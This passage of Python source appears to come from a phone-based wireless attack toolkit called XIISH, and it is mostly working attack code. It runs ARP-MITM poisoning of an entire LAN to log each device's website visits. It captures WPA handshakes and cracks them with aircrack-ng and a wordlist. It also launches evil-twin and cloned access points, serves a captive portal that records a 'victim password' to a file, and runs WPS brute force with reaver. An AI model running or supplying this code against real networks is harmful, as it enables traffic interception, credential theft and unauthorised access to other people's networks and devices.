        d = menu.ask("Domain to resolve (empty = quit)", default="")
        if not d:
            break
        name = site_display(d)
        known = site_lookup_any(d)
        if known:
            render.marker_ok(f"{d}  ->  {name}")
        else:
            render.note(f"{d}  ->  {name}  (pretty-fallback, not in map)")
    render.pause()


def _dev_identity(v):
    """Best display name for a device from its passive identity hints."""
    model = v.get("model") or ""
    host = v.get("hostname") or ""
    devtype = classify_device(
        v.get("vendor", ""), model, host, compose_os(v), v.get("manufacturer", ""))
    if devtype == "?":
        devtype = ""
    return host or model or devtype or "?"


def _dev_os(v):
    os_ = compose_os(v)
    if os_:
        return os_
    dt = v.get("devtype")
    return dt if dt and dt != "?" else ""


def site_monitor(app):
    if not SCAPY_OK:
        raise ToolMissing("python3-scapy", "apt install python3-scapy")
    nets = _netinfo()
    if not nets:
        render.warn("  no active IPv4 subnet — connect to a network first")
        render.pause()
        return
    iface, subnet = nets[0]
    myip = _my_ip(iface)
    hosts = _nmap_sn(app, subnet) if have("nmap") else []
    others = [h for h in hosts if h["ip"] != myip]
    gw = _gateway(subnet)
    items = [
        ("Whole network", f"ARP-MITM {len(others)} device(s) -> this phone"),
        ("One device", "ARP-MITM a single target"),
        ("Sniff only", "no poisoning — own traffic + broadcast"),
    ]
    res = menu.select("Watch mode", items, color=CYAN)
    if res[0] != "select":
        return
    mode = res[1]
    targets = []
    if mode == 1:
        ditems = [(f"{h['ip']}  {h['host']}", f"{h['vendor']}") for h in sorted(others, key=lambda x: x["ip"])]
        if not ditems:
            render.warn("  no other devices found on " + subnet)
            render.pause()
            return
        r2 = menu.select("Poison target", ditems, color=ORANGE)
        if r2[0] != "select":
            return
        targets = [others[r2[1]]["ip"]]
    elif mode == 0:
        targets = [h["ip"] for h in others]
    if mode in (0, 1) and not gw:
        render.warn("  gateway unknown — falling back to sniff-only")
        mode = 2
    store = TrafficStore()
    for h in hosts:
        store.set_device(h["ip"], h["mac"], h["vendor"])
        if h.get("host") and h["host"] != "?" and h["host"] != h["ip"]:
            store.identify(h["ip"], {"hostname": h["host"]})
    if myip:
        store.set_device(myip)
    if gw:
        store.set_device(gw)
    lan = ".".join(myip.split(".")[:3]) + "." if myip else None
    sniffer = Sniffer(iface, store, lan=lan)
    mirage = None
    if mode in (0, 1):
        try:
            mirage = ArpMirage(iface, targets, gw)
            n = mirage.start()
            render.marker_ok(f"ARP MITM live: {n} device(s) now routed via this phone")
        except RuntimeError as e:
            render.warn(f"  poisoning failed: {e}")
            render.note("  continuing sniff-only (own traffic + broadcast)")
            mirage = None
    sniffer.start()
    os.makedirs(app.config.sessions_dir(), exist_ok=True)
    logp = os.path.join(app.config.sessions_dir(), f"sites-{_ts()}.txt")
    render.note(f"live site monitor on {orange(subnet)} — log: {logp}")
    render.pause()
    paused = False
    follow = None
    feed = []
    tick = 0
    netnote = ""
    with raw_mode():
        while True:
            tick += 1
            if not paused and tick % 5 == 0:
                nets_now = _netinfo()
                if nets_now:
                    n_iface, n_cidr = nets_now[0]
                    myip_now = n_cidr.split("/")[0]
                    gw_now = _gateway(n_cidr)
                    if (myip_now, gw_now, n_iface, n_cidr) != (myip, gw, iface, subnet):
                        if myip_now and myip_now != myip:
                            store.set_device(myip_now)
                        if gw_now and gw_now != gw:
                            store.set_device(gw_now)
                        myip, gw, iface, subnet = myip_now, gw_now, n_iface, n_cidr
                        lan = ".".join(myip.split(".")[:3]) + "." if myip else None
                        netnote = f"  net: {iface} {subnet} (live)"
                elif myip or gw:
                    myip, gw = "", ""
                    netnote = "  network offline — waiting for link"
            if not paused:
                new_events = store.drain_feed()
                if new_events:
                    try:
                        with open(logp, "a") as f:
                            for ts, ip, site, via in new_events:
                                f.write(f"{time.strftime('%H:%M:%S', time.localtime(ts))} {ip} {site} {via}\n")
                    except OSError:
                        pass
                feed.extend(new_events)
                if len(feed) > 120:
                    del feed[:-120]
                render.clear()
                title = "Live site monitor"
                if follow:
                    title += f" — FOLLOWING {follow}"
                render.h1(title, ch="\u2500", col=OK)
                if myip or gw:
                    print(dim(f"  ours: me {myip or '?'}   router {gw or '?'}"))
                else:
                    print(dim("  ours: offline (no IP yet)"))
                if netnote:
                    print(dim(netnote))
                if mirage:
                    print(dim(f"  ARP-MITM on {iface} — traffic redirect active"))
                snap = store.snapshot()
                if follow:
                    snap = {k: v for k, v in snap.items() if k == follow}
                KNOWN = {}
                if myip:
                    KNOWN[myip] = ok("me")
                if gw:
                    KNOWN[gw] = warn("router")
                rows = []
                for ip, v in snap.items():
                    if not v["sites"] and ip not in KNOWN:
                        continue
                    if v["sites"]:
                        top = max(v["sites"].items(), key=lambda kv: kv[1]["last"])
                        rows.append((KNOWN.get(ip, ""), ip, v, top[0], top[1]["n"], top[1]["last"]))
                    elif ip in KNOWN:
                        rows.append((KNOWN[ip], ip, v, "", "-", "-"))
                rows.sort(key=lambda r: (not r[0], -int(r[5]) if isinstance(r[5], int) else 0))
                if rows:
                    trows = []
                    for rcell, ip, v, site, hits, last in rows[:14]:
                        dev = _dev_identity(v)
                        if ip == myip and (not dev or dev == "?"):
                            dev = "this device"
                        if ip == gw and (not dev or dev == "?"):
                            dev = "gateway"
                        sdis = site_display(site)[:16] if site else "-"
                        lasts = (time.strftime("%H:%M:%S", time.localtime(last))
                                 if isinstance(last, int) else "-")
                        trows.append((rcell, ip[:14], dev[:16], _dev_os(v)[:12],
                                      v["vendor"][:10], sdis, str(hits), lasts))
                    render.table(["tag", "IP", "device", "os", "vendor", "site", "hits", "last"], trows)
                else:
                    render.warn("  no site traffic yet — open something on the network")
                agg = {}
                for ip, v in snap.items():
                    for site, s in v["sites"].items():
                        agg[site] = agg.get(site, 0) + s["n"]
                if agg:
                    agg_rows = [(site_display(s)[:24], str(c), next(
                        (ip for ip in snap if s in snap[ip]["sites"]), "?"))
                        for s, c in sorted(agg.items(), key=lambda kv: kv[1], reverse=True)[:6]]
                    render.table(["site (network)", "hits", "dev"], agg_rows)
                if feed:
                    for ts, ip, site, via in feed[-8:]:
                        line = (f"{time.strftime('%H:%M:%S', time.localtime(ts))}  "
                                f"{ip:>15}  {site_display(site):<18}  {via}")
                        print(dim(line) if via == "DNS" else
                              magenta(line) if via == "SNI" else info(line))
                print(dim("  identity: passive fingerprint (DHCP/mDNS/UA/TCP) — best effort"))
                print(dim("  [q] quit  [p] pause  [f] follow  [s] save  [d] discard  [c] clear feed  (~1s)"))
            r, _, _ = select.select([sys.stdin], [], [], 1.0)
            if r:
                k = sys.stdin.read(1)
                if k in ("q", "Q"):
                    break
                elif k in ("p", "P"):
                    paused = not paused
                    if paused:
                        print(dim("  PAUSED — [p] resume  [s] save  [d] discard  [f] follow  [q] quit"))
                elif k in ("f", "F"):
                    ips = sorted(store.snapshot().keys())
                    if follow is None:
                        follow = next((i for i in ips if i != myip), ips[0] if ips else None)
                    else:
                        try:
                            idx = ips.index(follow)
                            follow = ips[idx + 1] if idx + 1 < len(ips) else None
                        except ValueError:
                            follow = ips[0] if ips else None
                elif k in ("s", "S"):
                    savep = os.path.join(app.config.sessions_dir(), f"sites-save-{_ts()}.txt")
                    try:
                        with open(savep, "w") as f:
                            snap = store.snapshot()
                            f.write(f"XIISH site snapshot {time.strftime('%Y-%m-%d %H:%M:%S')}\n")
                            f.write(f"mode: {'ARP-MITM' if mirage else 'sniff-only'} on {iface}"
                                    f" ({subnet}), devices: {len(snap)}\n\n")
                            for ip in sorted(snap):
                                v = snap[ip]
                                f.write(f"{ip}  {v['mac']}  {v['vendor']}")
                                for key in ("hostname", "os", "manufacturer", "model", "devtype"):
                                    val = v.get(key)
                                    if key == "os" and not val:
                                        val = compose_os(v)
                                    if val:
                                        f.write(f"  {key}={val}")
                                f.write("\n")
                                for site in sorted(v["sites"], key=lambda s: v["sites"][s]["n"], reverse=True):
                                    s = v["sites"][site]
                                    f.write(f"  {s['n']:>4}  {site_display(site):<24} {site}"
                                            f"  last {time.strftime('%H:%M:%S', time.localtime(s['last']))}\n")
                                f.write("\n")
                        print(ok(f"  saved snapshot: {savep}"))
                    except OSError as e:
                        render.warn(f"  save failed: {e}")
                    if paused:
                        print(dim("  PAUSED — [p] resume  [s] save  [d] discard  [f] follow  [q] quit"))
                elif k in ("d", "D"):
                    store.clear_sites()
                    feed = []
                    print(ok("  counters discarded — fresh start"))
                    if paused:
                        print(dim("  PAUSED — [p] resume  [s] save  [d] discard  [f] follow  [q] quit"))
                elif k in ("c", "C"):
                    feed = []
    sniffer.stop()
    if mirage:
        mirage.stop()
        render.marker_ok("ARP restored — network back to normal")
    render.pause()


def radio_survey(app):
    ifaces = _ifaces()
    if not ifaces:
        render.warn("  no wireless interfaces")
        render.pause()
        return
    iface = ifaces[0]
    pairs = []
    r = run(f"iw dev {iface} link 2>/dev/null")
    for line in r.out.splitlines():
        line = line.strip()
        if ":" in line and not line.startswith("Connected to"):
            k, v = line.split(":", 1)
            pairs.append((k.strip(), v.strip()[:55]))
    survey = run(f"iw dev {iface} survey dump 2>/dev/null | grep -E 'active time|busy time'")
    active = busy = 0
    for line in survey.out.splitlines():
        line = line.strip()
        if line.startswith("active time"):
            active = int(line.split()[-1])
        elif line.startswith("busy time"):
            busy = int(line.split()[-1])
    if active:
        pairs.append(("channel busy", f"{busy * 100 // active}% of sample"))
    gw = run("ip route 2>/dev/null | grep default | awk '{print $3}' | head -1").out.strip()
    if gw:
        r = run(f"ping -c 4 -W 1 {gw} 2>/dev/null | tail -1")
        pairs.append(("gateway ping", r.out.strip() or "no reply"))
    render.kv(f"Radio survey — {iface}", pairs)
    render.note("busy% is the radio's contention on the current channel — 0% means clean air")
    render.pause()


def capture(app):
    ifaces = _ifaces()
    if not ifaces:
        render.warn("  no wireless interfaces")
        render.pause()
        return
    iface = ifaces[0]
    if not have("tcpdump"):
        raise ToolMissing("tcpdump")
    dur = menu.ask("Capture duration in seconds (0 = manual stop)", default="60")
    try:
        dur = int(dur or 60)
    except ValueError:
        dur = 60
    os.makedirs(app.config.sessions_dir(), exist_ok=True)
    outfile = os.path.join(app.config.sessions_dir(), f"wpa-{iface}-{_ts()}.pcap")
    render.note(f"capturing WPA handshakes (EAPOL) on {orange(iface)} → {orange(outfile)}")
    render.warn("  this captures 4-way handshake frames in managed mode — a client must associate")
    if dur > 0:
        render.note(f"stopping after {dur}s or Ctrl-C")
    cmd = f"tcpdump -i {iface} -w {outfile} ether proto 0x888e"
    if dur > 0:
        cmd += f" -G {dur} -W 1"
    try:
        run(cmd, timeout=dur + 10 if dur > 0 else 300, capture=False)
    except XiishError as e:
        render.warn(f"  capture ended: {e}")
    if os.path.exists(outfile) and os.path.getsize(outfile) > 0:
        sz = os.path.getsize(outfile)
        render.marker_ok(f"saved {sz} bytes → {orange(outfile)}")
        render.note("crack later: aircrack-ng -w wordlist " + outfile)
        bssid = menu.ask("target BSSID to check handshake? (empty = skip)", default="")
        if bssid and have("aircrack-ng"):
            r = run(f"aircrack-ng {outfile} 2>/dev/null | grep -E 'WPA|handshake|network' | head -10")
            render.panel("aircrack-ng check", r.out)
    else:
        render.marker_warn("no frames captured (interface in managed mode only sees own traffic)")
    render.pause()


def crack_handshake(app):
    caps = sorted(glob.glob(os.path.join(app.config.sessions_dir(), "wpa-*.pcap")),
                  key=os.path.getmtime, reverse=True)
    if not caps:
        render.warn("  no captured handshakes in sessions/ — capture one first")
        render.pause()
        return
    if not have("aircrack-ng"):
        raise ToolMissing("aircrack-ng", "apt install aircrack-ng")
    target = caps[0]
    render.note("newest capture: " + orange(target))
    wl = "/usr/share/wordlists/rockyou.txt"
    if not os.path.exists(wl):
        wl = menu.ask("Wordlist path", default="")
        if not wl:
            return
    render.note(f"aircrack-ng -w {wl} {target} — brute force may take a long time")
    try:
        run(f"aircrack-ng -w {wl} {target}", timeout=3600, capture=False, cap=False)
    except XiishError as e:
        render.warn(f"  cracker ended: {e}")
    render.pause()


def _ask_ap_base(ssid_default="Free_WiFi"):
    ssid = menu.ask("Fake AP SSID", default=ssid_default)
    if not ssid:
        return None
    ch, band = _ap_params()
    return ssid, ch, band


def evil_twin(app):
    if not have("hostapd"):
        raise ToolMissing("hostapd", "apt install hostapd")
    if not have("dnsmasq"):
        raise ToolMissing("dnsmasq", "apt install dnsmasq")
    out = _ask_ap_base()
    if not out:
        return
    ssid, ch, band = out
    iface, phyid = _first_phy()
    os.makedirs(app.config.sessions_dir(), exist_ok=True)
    base = os.path.join(app.config.sessions_dir(), f"eviltwin-{_ts()}")
    hostapd_c = f"{base}-hostapd.conf"
    dnsmasq_c = f"{base}-dnsmasq.conf"
    with open(hostapd_c, "w") as f:
        f.write(f"interface=ap0\ndriver=nl80211\nssid={ssid}\nchannel={ch}\nhw_mode={band}\n"
                "ignore_broadcast_ssid=0\nauth_algs=1\nwpa=0\n")
    with open(dnsmasq_c, "w") as f:
        f.write("interface=ap0\ndhcp-range=10.10.0.10,10.10.0.100,12h\n"
                "dhcp-option=3,10.10.0.1\ndhcp-option=6,10.10.0.1\n")
    render.marker_ok(f"configs written: {orange(hostapd_c)} + {orange(dnsmasq_c)}")
    if not menu.confirm("Start AP now? (requires AP mode on " + iface + ")", default_no=False):
        return
    if not _ap_up(iface, phyid, hostapd_c, dnsmasq_c):
        render.pause()
        return
    render.note("starting hostapd (Ctrl-C stops ap, see output)...")
    try:
        run(f"hostapd -dd {hostapd_c}", timeout=300, capture=False)
    except XiishError as e:
        render.warn(f"  hostapd stopped: {e}")
    finally:
        _ap_down()
    render.marker_ok("ap0 removed, interface restored")
    render.note("clients connecting to the fake AP can be monitored; NAT to internet requires iptables masquerade")
    render.pause()


def captive_portal(app):
    if not have("hostapd"):
        raise ToolMissing("hostapd", "apt install hostapd")
    if not have("dnsmasq"):
        raise ToolMissing("dnsmasq", "apt install dnsmasq")
    out = _ask_ap_base("Free_WiFi")
    if not out:
        return
    ssid, ch, band = out
    iface, phyid = _first_phy()
    os.makedirs(app.config.sessions_dir(), exist_ok=True)
    base = os.path.join(app.config.sessions_dir(), f"portal-{_ts()}")
    hostapd_c = base + "-hostapd.conf"
    dnsmasq_c = base + "-dnsmasq.conf"
    creds = base + "-creds.txt"
    page_f = base + "-index.html"
    script = base + "-portal.py"
    with open(hostapd_c, "w") as f:
        f.write(f"interface=ap0\ndriver=nl80211\nssid={ssid}\nchannel={ch}\nhw_mode={band}\n"
                "ignore_broadcast_ssid=0\nauth_algs=1\nwpa=0\n")
    with open(dnsmasq_c, "w") as f:
        f.write("interface=ap0\ndhcp-range=10.10.0.10,10.10.0.100,12h\n"
                "dhcp-option=3,10.10.0.1\ndhcp-option=6,10.10.0.1\n"
                "address=/#/10.10.0.1\n")
    with open(page_f, "w") as f:
        f.write(PORTAL_PAGE)
    with open(script, "w") as f:
        f.write(PORTAL_SERVER)
    render.marker_ok("portal assets written — all DNS to 10.10.0.1, POST /password captured")
    if not menu.confirm("Start captive portal AP now?", default_no=False):
        return
    if not _ap_up(iface, phyid, hostapd_c, dnsmasq_c):
        render.pause()
        return
    run(f"python3 {script} {creds} {page_f} &", timeout=5, detach=True)
    render.warn("  portal live at http://10.10.0.1 — victim password goes to " + orange(creds))
    render.note("starting hostapd (Ctrl-C stops)...")
    try:
        run(f"hostapd -dd {hostapd_c}", timeout=300, capture=False)
    except XiishError as e:
        render.warn(f"  hostapd stopped: {e}")
    finally:
        _ap_down()
        run("pkill -f 'portal.py' 2>/dev/null", timeout=5)
    render.marker_ok("AP + portal stopped")
    if os.path.exists(creds) and os.path.getsize(creds):
        render.marker_ok(f"credentials captured → {orange(creds)}")
    else:
        render.warn("no credentials captured this run")
    render.pause()


def clone_ap(app):
    if not have("hostapd"):
        raise ToolMissing("hostapd", "apt install hostapd")
    rows = _load_scan()
    if not rows:
        render.warn("  no saved scan — run 'Scan networks' first")
        render.pause()
        return
    items = []
    for x in rows[:20]:
        ch = _ch(x.get("freq"))
        items.append((f"{x['ssid'][:24]}  {x['bssid']}", f"ch {ch}  {x.get('signal', '?')}"))
    res = menu.select("Clone target AP (from last scan)", items, color=ORANGE)
    if res[0] != "select":
        return
    t = rows[res[1]]
    ssid = t["ssid"]
    bssid = t["bssid"]
    try:
        freq = int(t.get("freq") or 2412)
    except (TypeError, ValueError):
        freq = 2412
    ch = _FREQ_CH.get(freq) or ((freq - 5000) // 5 if 5000 < freq <= 5875 else 6)
    hw = "a" if freq > 5000 else "g"
    sta = _sta_channel()
    if sta:
        sch, sband = sta
        if sch != ch:
            render.warn(f"  your WiFi link is on ch {sch} — clone channel forced to ch {sch} "
                        "so your own connection stays alive (firmware = same-channel only)")
            ch, hw = sch, sband
    hidden = 1 if ssid == "(hidden)" else 0
    os.makedirs(app.config.sessions_dir(), exist_ok=True)
    conf = os.path.join(app.config.sessions_dir(), f"clone-{_ts()}.conf")
    with open(conf, "w") as f:
        f.write(f"interface=ap0\ndriver=nl80211\nssid={ssid}\nhw_mode={hw}\nchannel={ch}\n"
                f"bssid={bssid}\nignore_broadcast_ssid={hidden}\nauth_algs=1\nwpa=0\n")
    render.note(f"clone: SSID {orange(ssid)}  BSSID {orange(bssid)}  ch {ch}  ({hw} band)")
    if not menu.confirm("Start impersonation AP now?", default_no=False):
        return
    iface, phyid = _first_phy()
    if not _ap_up(iface, phyid, conf, None):
        render.pause()
        return
    render.warn("  matched clients may auto-reassociate; forcing them off needs a monitor dongle (deauth)")
    try:
        run(f"hostapd {conf}", timeout=300, capture=False)
    except XiishError as e:
        render.warn(f"  hostapd stopped: {e}")
    finally:
        _ap_down()
    render.pause()


def hotspot(app):
    if not have("hostapd"):
        raise ToolMissing("hostapd", "apt install hostapd")
    if not have("dnsmasq"):
        raise ToolMissing("dnsmasq", "apt install dnsmasq")
    ssid = menu.ask("Hotspot SSID", default="xiish-ap")
    psk = menu.ask("WPA2 passphrase (8+ chars)", default="", secret=True)
    if not psk or len(psk) < 8:
        render.warn("  passphrase too short — aborting")
        render.pause()
        return
    ch, band = _ap_params()
    iface, phyid = _first_phy()
    uplink = _ifaces()[0] if _ifaces() else (platform.default_iface() or "wlan0")
    os.makedirs(app.config.sessions_dir(), exist_ok=True)
    base = os.path.join(app.config.sessions_dir(), f"ap-{_ts()}")
    conf = base + "-hostapd.conf"
    dnsmasq_c = base + "-dnsmasq.conf"
    with open(conf, "w") as f:
        f.write(f"interface=ap0\ndriver=nl80211\nssid={ssid}\nchannel={ch}\nhw_mode={band}\n"
                f"wpa=2\nwpa_passphrase={psk}\nwpa_key_mgmt=WPA-PSK\nwpa_pairwise=CCMP\n")
    with open(dnsmasq_c, "w") as f:
        f.write("interface=ap0\ndhcp-range=10.10.0.10,10.10.0.100,12h\n"
                "dhcp-option=3,10.10.0.1\ndhcp-option=6,208.67.222.222,8.8.8.8\n")
    if not menu.confirm(f"Start AP now? (ch {ch} {band}, clients NAT through {uplink})"):
        return
    if not _ap_up(iface, phyid, conf, dnsmasq_c, "10.10.0.1/24"):
        render.pause()
        return
    if not _nat_up(uplink):
        render.warn("  NAT masquerade rule failed — clients get IPs but no internet")
    render.note("hotspot live: 10.10.0.1/24, DHCP + NAT on, clients reach the internet via " + orange(uplink))
    try:
        run(f"hostapd {conf}", timeout=300, capture=False)
    except XiishError as e:
        render.warn(f"  hostapd stopped: {e}")
    finally:
        _nat_down(uplink)
        _ap_down()
    render.pause()


def wpa_connect(app):
    if not have("wpa_supplicant"):
        raise ToolMissing("wpa_supplicant", "apt install wpasupplicant")
    iface = menu.ask("Interface", default=platform.default_iface() or "wlan0")
    profiles = _profile_names()
    ssid = None
    hidden = False
    psk = None
    if profiles:
        items = [("(new connection)", "enter ssid/passphrase")] + [(p, "saved profile") for p in profiles]
        res = menu.select("Use saved profile?", items, color=CYAN)
        if res[0] == "select":
            if res[1] > 0:
                confp = os.path.join(_profiles_dir(), profiles[res[1] - 1] + ".conf")
                with open(confp, encoding="utf-8") as f:
                    content = f.read()
                m = re.search(r'ssid="([^"]*)"', content)
                mp = re.search(r'psk=([^\n]+)', content)
                mh = re.search(r"scan_ssid=1", content)
                if m and mp:
                    ssid, psk, hidden = m.group(1), mp.group(1).strip(), bool(mh)
    if ssid is None:
        ssid = menu.ask("SSID", default="")
        if not ssid:
            return
        hidden = menu.confirm("Hidden SSID?", default_no=True)
        psk = menu.ask("Passphrase", default="", secret=True)
        if menu.confirm(f"Save as profile '{ssid}'?", default_no=True):
            safe = re.sub(r"[^A-Za-z0-9_.-]", "_", ssid)[:40]
            with open(os.path.join(_profiles_dir(), f"{safe}.conf"), "w") as f:
                f.write(_wpa_conf(ssid, psk, hidden))
            render.marker_ok(f"profile saved: {orange(safe + '.conf')} in ~/.xiish/wifi-profiles/")
    os.makedirs(app.config.sessions_dir(), exist_ok=True)
    conf = os.path.join(app.config.sessions_dir(), f"wpa-{_ts()}.conf")
    with open(conf, "w") as f:
        f.write(_wpa_conf(ssid, psk, hidden))
    render.warn("  note: Android's supplicant usually owns this radio — connection may conflict")
    if not menu.confirm(f"Connect {iface} to '{ssid}' now?"):
        return
    run(f"wpa_supplicant -B -i {iface} -c {conf}", timeout=15)
    r = run(f"dhclient {iface} 2>&1 || udhcpc -i {iface} -q 2>&1", timeout=60)
    r2 = run(f"ip -4 addr show {iface} | grep inet")
    if r2.out.strip():
        render.marker_ok(f"{iface}: {r2.out.strip()}")
    else:
        render.marker_warn("no DHCP lease — check passphrase / AP")
    if menu.confirm("Disconnect and kill wpa_supplicant?", default_no=True):
        run(f"wpa_cli -i {iface} terminate 2>/dev/null || pkill -f 'wpa_supplicant -B -i {iface}'", timeout=10)
        render.note(f"{iface} wpa_supplicant terminated")
    render.pause()


def extnic(app):
    r = run("lsusb 2>/dev/null | grep -iE 'realtek|ralink|atheros|mediatek|broadcom|intel|802|wifi|wireless'")
    pairs = [("USB wireless", r.out.strip() or "no WiFi dongle detected on USB")]
    r = run("ip -br link 2>/dev/null")
    wlan1 = any(l.split()[0] == "wlan1" for l in r.out.splitlines())
    pairs.append(("wlan1 (external NIC)", "present" if wlan1 else "absent"))
    render.kv("External NIC (wlan1 dongle)", pairs)
    if not wlan1:
        render.note("plug an RTL8812AU/88XXAU dongle via OTG + hub, then run usb-wireup (USB module)")
        render.pause()
        return
    if not menu.confirm("Bring wlan1 up?", default_no=False):
        return
    run("ip link set wlan1 up", timeout=10)
    r = run("iw dev wlan1 info 2>/dev/null | grep -iE 'type|ssid|wiphy'")
    render.panel("wlan1 info", r.out.strip() or "?")
    wiphy = run("iw dev wlan1 info 2>/dev/null | grep -oE 'wiphy [0-9]+' | awk '{print $2}'").out.strip()
    mon = ""
    if wiphy:
        mon = run(f"iw phy phy{wiphy} info 2>/dev/null | grep -c '\\t\\tmonitor'").out.strip()
    if mon and mon != "0":
        if menu.confirm("Switch wlan1 to monitor mode?", default_no=False):
            run("ip link set wlan1 down", timeout=10)
            r = run("iw dev wlan1 set type monitor 2>&1", timeout=10)
            run("ip link set wlan1 up", timeout=10)
            if r.rc == 0:
                render.marker_ok("monitor mode ON — wlan1 can sniff")
            else:
                render.marker_warn("monitor mode failed: " + r.out.strip())
            if have("airodump-ng") and r.rc == 0:
                bssid = menu.ask("airodump target BSSID (empty = all)", default="")
                ch = menu.ask("Channel (empty = hop)", default="")
                cmd = "airodump-ng wlan1"
                if bssid:
                    cmd += f" --bssid {bssid}"
                if ch:
                    cmd += f" -c {ch}"
                render.note("running " + orange(cmd) + " (Ctrl-C back)")
                try:
                    run(cmd, timeout=3600, capture=False, cap=False)
                except XiishError as e:
                    render.warn(f"  airodump ended: {e}")
    else:
        render.warn("  phy does not advertise monitor — need an RTL8812AU dongle")
        render.note("  managed-mode tools still work on wlan1 (scan, connect, handshake)")
    run("ip link set wlan1 up 2>/dev/null", timeout=10)
    render.pause()


def wifite_run(app):
    if not have("wifite"):
        raise ToolMissing("wifite", "apt install wifite")
    if not _mon_capable():
        render.warn("  wifite's monitor/capture flows need an interface in MONITOR mode.")
        render.note("  wlan0 is built-in fullmac — plug an RTL8812AU dongle (wlan1, via USB > wireup)")
        render.note("  and bring it up with External NIC > switch to monitor first.")
        render.pause()
        return
    render.note("launching wifite (automated WiFi audit). Exit to return.")
    run("wifite", timeout=3600, capture=False)


def reaver_run(app):
    if not have("reaver"):
        raise ToolMissing("reaver", "apt install reaver")
    iface = _mon_iface()
    if not iface:
        render.warn("  reaver needs an interface in MONITOR mode (WPS brute-force)")
        render.note("  wlan0 fullmac cannot monitor. Plug an RTL8812AU dongle and set wlan1 to monitor")
        render.note("  via 'External NIC' in this menu first.")
        render.pause()
        return
    bssid = menu.ask("Target BSSID", default="")
    if not bssid:
        return
    ch = menu.ask("Channel", default="6")
    render.warn("  reaver needs the target within range; WPS must be enabled (rare nowadays)")
    pixie = have("pixiewps")
    items = [
        ("Classic WPS brute", f"reaver -i {iface} -b {bssid} -c {ch} -vvv"),
        ("Pixie dust (if vulnerable)", f"reaver -i {iface} -b {bssid} -c {ch} -K 1 -vvv" if pixie else None),
    ]
    items = [i for i in items if i[1]]
    res = menu.select("reaver mode", [(i[0], i[1][:50]) for i in items], color=ORANGE)
    if res[0] != "select":
        return
    label, cmd = items[res[1]]
    render.note(f"running: {orange(cmd)} (Ctrl-C breaks)")
    try:
        run(cmd, timeout=1800, capture=False)
    except XiishError as e:
        render.warn(f"  reaver ended: {e}")
    render.pause()


def _plan(app):
    p = os.path.join(app.config.get("base_dir"), "docs/ROADMAP.md")
    try:
        with open(p, encoding="utf-8") as f:
            lines = f.read().splitlines()
    except OSError:
        render.warn(f"  plan file not found: {p}")
        render.pause()
        return
    menu.pager(lines, title="Roadmap", color=ORANGE)


def entry(app):
    return submenu(app, "Wi-Fi Arsenal", [
        ("Status", "iw dev, modes, reg domain, link, traffic", status),
        ("Monitor capability report", "is monitor mode possible? (fullmac: no)", mon_cap),
        ("Update plan", "WiFi & BT roadmap — what gets fixed next", _plan),
        ("Scan networks", "iw scan sorted, saved CSV + clone targets", scan),
        ("Connected devices", "ARP audit: IP / MAC / vendor / host", connected_devices),
        ("Device inspector", "pick a device → port scan + report", device_inspector),
        ("Live connection monitor", "watch devices join/leave in real time", live_monitor),
        ("Network map (ranges)", "every subnet, IP ranges, gateways, devices", net_map),
        ("Live site monitor", "real-time which website each device uses (ARP MITM)", site_monitor),
        ("Site name lookup", "resolve any domain to its real name (built-in map)", site_lookup),
        ("Radio survey", "channel busy%, link, gateway latency", radio_survey),
        ("WPA handshake capture", "tcpdump EAPOL in managed mode", capture),
        ("Crack captured handshake", "aircrack-ng vs newest sessions/ pcap", crack_handshake),
        ("Evil twin AP", "hostapd + dnsmasq generator/launcher", evil_twin),
        ("Captive portal (evil twin)", "fake login page, creds captured", captive_portal),
        ("Clone & impersonate AP", "clone SSID/BSSID/channel from scan", clone_ap),
        ("Hotspot (WPA2 AP)", "legit AP on ap0 with passphrase", hotspot),
        ("Connect via wpa_supplicant", "managed-mode join with DHCP", wpa_connect),
        ("External NIC (wlan1)", "dongle detect, monitor mode, airodump", extnic),
        ("wifite", "automated WiFi audit", wifite_run),
        ("reaver / pixiewps", "WPS attacks (target must support WPS)", reaver_run),
    ])


ACTIONS = {
    "status": (status, "wifi status"),
    "monitor": (mon_cap, "monitor capability"),
    "plan": (_plan, "wifi/bt update plan"),
    "scan": (scan, "scan networks"),
    "clients": (connected_devices, "connected devices audit"),
    "inspect": (device_inspector, "device port scan"),
    "live": (live_monitor, "live connection monitor"),
    "netmap": (net_map, "network map and IP ranges"),
    "sites": (site_monitor, "live site monitor per device"),
    "sitelookup": (site_lookup, "resolve domain to real name"),
    "survey": (radio_survey, "radio survey"),
    "capture": (capture, "handshake capture"),
    "crack": (crack_handshake, "crack captured handshake"),
    "eviltwin": (evil_twin, "evil twin AP"),
    "portal": (captive_portal, "captive portal evil twin"),
    "clone": (clone_ap, "clone & impersonate AP"),
    "hotspot": (hotspot, "wpa2 hotspot"),
    "connect": (wpa_connect, "wpa_supplicant connect"),
    "extnic": (extnic, "external NIC / dongle"),
    "wifite": (wifite_run, "run wifite"),
    "reaver": (reaver_run, "wps attack"),
}
